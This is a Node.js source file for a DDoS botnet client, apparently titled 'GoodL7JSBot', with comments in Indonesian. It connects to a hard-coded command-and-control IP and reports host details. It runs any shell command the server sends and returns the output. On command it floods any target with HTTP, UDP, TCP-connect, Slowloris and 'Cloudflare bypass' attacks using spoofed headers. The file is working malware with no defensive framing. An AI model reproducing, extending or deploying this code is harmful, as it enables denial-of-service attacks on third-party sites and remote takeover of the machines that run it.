const net = require('net');
const tls = require('tls');
const http = require('http');
const https = require('https');
const crypto = require('crypto');
const os = require('os');
const child_process = require('child_process');

// CONFIG - EDIT SESUAI C2 SERVER
const C2_SERVER_IP = "139.59.99.245";  // Ganti dengan IP C2 server
const C2_SERVER_PORT = 22;             // Ganti dengan port C2 server
const BOT_VERSION = "1.0";

class GoodL7JSBot {
    constructor() {
        this.running = true;
        this.botId = null;
        this.attacks = new Map();
        this.connection = null;
        this.config = this.getSystemInfo();
        this.attackPower = this.calculatePower();
        
        this.generateBotId();
    }
    
    generateBotId() {
        const hostname = os.hostname();
        const random = Math.floor(Math.random() * 9999);
        this.botId = `${hostname}_${process.pid}_${random}`;
    }
    
    getSystemInfo() {
        return {
            os: os.platform(),
            osVersion: os.release(),
            arch: os.arch(),
            cpuCores: os.cpus().length,
            totalMem: Math.round(os.totalmem() / (1024 ** 3)), // GB
            hostname: os.hostname(),
            nodeVersion: process.version
        };
    }
    
    calculatePower() {
        const power = (this.config.cpuCores * 10) + (this.config.totalMem * 5);
        return Math.min(100, Math.max(10, power));
    }
    
    connectToC2() {
        console.log(`[+] Connecting to C2: ${C2_SERVER_IP}:${C2_SERVER_PORT}`);
        
        this.connection = net.createConnection({
            host: C2_SERVER_IP,
            port: C2_SERVER_PORT
        }, () => {
            console.log(`[+] Connected to C2 as ${this.botId}`);
            
            // Send bot info
            const botInfo = {
                id: this.botId,
                os: this.config.os,
                osVersion: this.config.osVersion,
                arch: this.config.arch,
                power: this.attackPower,
                version: BOT_VERSION,
                hostname: this.config.hostname
            };
            
            this.connection.write(`BOT_INFO:${JSON.stringify(botInfo)}\n`);
            this.startCommandListener();
        });
        
        this.connection.on('error', (err) => {
            console.log(`[-] Connection error: ${err.message}`);
            setTimeout(() => this.reconnect(), 30000);
        });
        
        this.connection.on('close', () => {
            console.log('[-] Connection closed');
            setTimeout(() => this.reconnect(), 10000);
        });
    }
    
    reconnect() {
        if (this.running) {
            this.connectToC2();
        }
    }
    
    startCommandListener() {
        let buffer = '';
        
        this.connection.on('data', (data) => {
            buffer += data.toString();
            
            const lines = buffer.split('\n');
            buffer = lines.pop() || '';
            
            for (const line of lines) {
                if (line.trim()) {
                    this.processCommand(line.trim());
                }
            }
        });
    }
    
    processCommand(command) {
        if (command.startsWith('CMD:')) {
            const cmd = command.substring(4);
            this.executeCommand(cmd);
            
        } else if (command.startsWith('ATTACK:')) {
            try {
                const attackData = JSON.parse(command.substring(7));
                this.launchAttack(attackData);
            } catch (err) {
                console.log(`[-] Invalid attack command: ${err.message}`);
            }
            
        } else if (command === 'PING') {
            this.connection.write('PONG\n');
            
        } else if (command === 'SYSINFO') {
            const info = {
                id: this.botId,
                os: this.config.os,
                power: this.attackPower,
                status: 'active',
                attacks: this.attacks.size
            };
            this.connection.write(`SYSINFO:${JSON.stringify(info)}\n`);
            
        } else if (command === 'UPDATE') {
            this.updatePayload();
            
        } else if (command === '!kill') {
            this.running = false;
            this.connection.end();
            process.exit(0);
        }
    }
    
    executeCommand(cmd) {
        if (cmd.startsWith('!')) {
            // Special commands
            if (cmd === '!restart') {
                this.connection.write('CMD_RESULT:Restarting...\n');
                setTimeout(() => {
                    process.exit(1);
                }, 1000);
            } else if (cmd.startsWith('!download ')) {
                const url = cmd.substring(10);
                this.downloadFile(url);
            }
        } else {
            // Shell command
            child_process.exec(cmd, { timeout: 10000 }, (error, stdout, stderr) => {
                let result = '';
                if (error) {
                    result = `Error: ${error.message}`;
                } else if (stderr) {
                    result = `Stderr: ${stderr}`;
                } else {
                    result = stdout;
                }
                
                // Truncate if too long
                if (result.length > 500) {
                    result = result.substring(0, 500) + '...';
                }
                
                this.connection.write(`CMD_RESULT:${result}\n`);
            });
        }
    }
    
    downloadFile(url) {
        // Implementation for file download
        this.connection.write('CMD_RESULT:Download feature not implemented\n');
    }
    
    launchAttack(attackData) {
        const attackId = attackData.id || 'unknown';
        const method = attackData.method || 'HTTP-FLOOD';
        const target = attackData.target;
        const port = attackData.port || 80;
        const duration = attackData.duration || 60;
        const threads = attackData.threads || 10;
        
        console.log(`[+] Starting attack ${attackId}: ${method} -> ${target}:${port}`);
        
        // Send confirmation
        this.connection.write(`ATTACK_STARTED:${attackId}\n`);
        
        // Start attack
        const attackFunction = this.getAttackFunction(method);
        if (attackFunction) {
            const attackThread = setTimeout(() => {
                // Attack will run in background
            }, 100);
            
            this.attacks.set(attackId, {
                thread: attackThread,
                startTime: Date.now(),
                duration: duration * 1000
            });
            
            // Execute attack
            attackFunction.call(this, target, port, duration, threads);
            
            // Set timeout to mark as completed
            setTimeout(() => {
                this.attacks.delete(attackId);
                this.connection.write(`ATTACK_COMPLETED:${attackId}\n`);
            }, duration * 1000);
        }
    }
    
    getAttackFunction(method) {
        const attackMethods = {
            'HTTP-FLOOD': this.httpFlood,
            'UDP-FLOOD': this.udpFlood,
            'TCP-SYN': this.tcpSynFlood,
            'SLOWLORIS': this.slowloris,
            'CF-BYPASS': this.cfBypass
        };
        
        return attackMethods[method] || this.httpFlood;
    }
    
    httpFlood(target, port, duration, threads) {
        const targetUrl = `http://${target}:${port}`;
        
        for (let i = 0; i < threads; i++) {
            setImmediate(() => {
                const interval = setInterval(() => {
                    const options = {
                        hostname: target,
                        port: port,
                        path: '/?' + crypto.randomBytes(8).toString('hex'),
                        method: 'GET',
                        headers: this.generateHeaders()
                    };
                    
                    const req = http.request(options, (res) => {
                        res.on('data', () => {});
                        res.on('end', () => {});
                    });
                    
                    req.on('error', () => {});
                    req.setTimeout(5000, () => req.destroy());
                    req.end();
                }, 100);
                
                // Stop after duration
                setTimeout(() => clearInterval(interval), duration * 1000);
            });
        }
    }
    
    udpFlood(target, port, duration, threads) {
        const dgram = require('dgram');
        
        for (let i = 0; i < threads; i++) {
            const socket = dgram.createSocket('udp4');
            const packet = crypto.randomBytes(1024);
            
            const interval = setInterval(() => {
                for (let j = 0; j < 10; j++) {
                    socket.send(packet, port, target, (err) => {
                        if (err) socket.close();
                    });
                }
            }, 10);
            
            setTimeout(() => {
                clearInterval(interval);
                socket.close();
            }, duration * 1000);
        }
    }
    
    tcpSynFlood(target, port, duration, threads) {
        // Simple TCP connection flood
        for (let i = 0; i < threads; i++) {
            setInterval(() => {
                const socket = new net.Socket();
                socket.setTimeout(2000);
                
                socket.connect(port, target, () => {
                    socket.end();
                });
                
                socket.on('error', () => {
                    socket.destroy();
                });
                
                socket.on('timeout', () => {
                    socket.destroy();
                });
            }, 100);
        }
    }
    
    slowloris(target, port, duration, threads) {
        // Basic slowloris implementation
        const sockets = [];
        
        for (let i = 0; i < threads * 10; i++) {
            const socket = net.createConnection(port, target);
            
            socket.on('connect', () => {
                socket.write(`GET /?${crypto.randomBytes(8).toString('hex')} HTTP/1.1\r\n`);
                socket.write(`Host: ${target}\r\n`);
                socket.write('User-Agent: Mozilla/5.0\r\n');
                socket.write('Accept: text/html\r\n');
                // Don't complete the request
            });
            
            sockets.push(socket);
            
            // Keep alive
            setInterval(() => {
                if (socket.writable) {
                    socket.write(`X-a: ${crypto.randomBytes(2).toString('hex')}\r\n`);
                }
            }, 15000);
        }
        
        // Cleanup after duration
        setTimeout(() => {
            sockets.forEach(socket => socket.destroy());
        }, duration * 1000);
    }
    
    cfBypass(target, port, duration, threads) {
        // Cloudflare bypass with custom headers
        const targetUrl = `https://${target}`;
        
        for (let i = 0; i < threads; i++) {
            setInterval(() => {
                const options = {
                    hostname: target,
                    port: 443,
                    path: '/',
                    method: 'GET',
                    headers: this.generateCFHeaders(),
                    rejectUnauthorized: false
                };
                
                const req = https.request(options, (res) => {
                    res.on('data', () => {});
                    res.on('end', () => {});
                });
                
                req.on('error', () => {});
                req.setTimeout(5000, () => req.destroy());
                req.end();
            }, 500);
        }
    }
    
    generateHeaders() {
        const userAgents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15'
        ];
        
        return {
            'Host': 'localhost',
            'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)],
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache',
            'X-Forwarded-For': this.generateRandomIP()
        };
    }
    
    generateCFHeaders() {
        const headers = this.generateHeaders();
        
        // Additional Cloudflare headers
        headers['Accept'] = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8';
        headers['Accept-Encoding'] = 'gzip, deflate, br';
        headers['Sec-Fetch-Dest'] = 'document';
        headers['Sec-Fetch-Mode'] = 'navigate';
        headers['Sec-Fetch-Site'] = 'none';
        headers['Sec-Fetch-User'] = '?1';
        headers['Upgrade-Insecure-Requests'] = '1';
        headers['Cookie'] = `cf_clearance=${crypto.randomBytes(16).toString('hex')}`;
        
        return headers;
    }
    
    generateRandomIP() {
        return `${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}`;
    }
    
    updatePayload() {
        this.connection.write('UPDATE_READY\n');
        // Implementation for receiving new payload
        this.connection.write('UPDATE_ERROR:Not implemented\n');
    }
    
    start() {
        // Hide window title on Windows
        if (process.platform === 'win32') {
            process.title = 'GoodL7 Bot';
        }
        
        // Connect to C2
        this.connectToC2();
        
        // Keep process alive
        setInterval(() => {
            // Clean up completed attacks
            const now = Date.now();
            for (const [attackId, attack] of this.attacks) {
                if (now > attack.startTime + attack.duration) {
                    this.attacks.delete(attackId);
                }
            }
        }, 1000);
    }
}

// Start bot
const bot = new GoodL7JSBot();
bot.start();

// Keep process alive
setInterval(() => {}, 1000);